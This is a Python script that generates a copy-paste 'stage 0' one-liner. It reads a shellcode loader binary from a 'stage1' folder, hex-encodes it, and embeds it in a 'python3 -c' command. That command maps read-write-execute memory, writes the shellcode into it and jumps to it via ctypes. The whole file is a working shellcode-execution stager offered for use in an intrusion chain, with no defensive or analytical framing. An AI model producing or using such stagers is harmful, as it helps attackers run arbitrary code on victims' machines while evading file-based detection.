import argparse
import sys
import os
import binascii

def generate_one_liner():
    loader_path = os.path.join(os.path.dirname(__file__), "../stage1/loader.bin")

    try:
        with open(loader_path, "rb") as f:
            shellcode = f.read()
    except FileNotFoundError:
        print(f"[!] Loader binary not found: {loader_path}")
        return

    shellcode_hex = binascii.hexlify(shellcode).decode()

    # The Logic:
    # 1. Decode hex to bytes
    # 2. mmap(RXW) - Note: Python mmap signatures vary.
    # 3. Write shellcode
    # 4. Jump

    # Python 3: mmap(fileno, length, flags=MAP_SHARED, prot=PROT_WRITE|PROT_READ, access=ACCESS_DEFAULT[, offset])
    # flags=34 (MAP_PRIVATE | MAP_ANONYMOUS), prot=7 (RWX)

    script = f"import ctypes,mmap,binascii;s=binascii.unhexlify('{shellcode_hex}');m=mmap.mmap(-1,len(s),flags=34,prot=7);m.write(s);ctypes.CFUNCTYPE(ctypes.c_void_p)(ctypes.addressof(ctypes.c_int.from_buffer(m)))()"

    print("-" * 80)
    print("EDA STAGE 0 VECTOR (Copy-Paste)")
    print("-" * 80)
    print(f"python3 -c \"{script}\"")
    print("-" * 80)

if __name__ == "__main__":
    generate_one_liner()
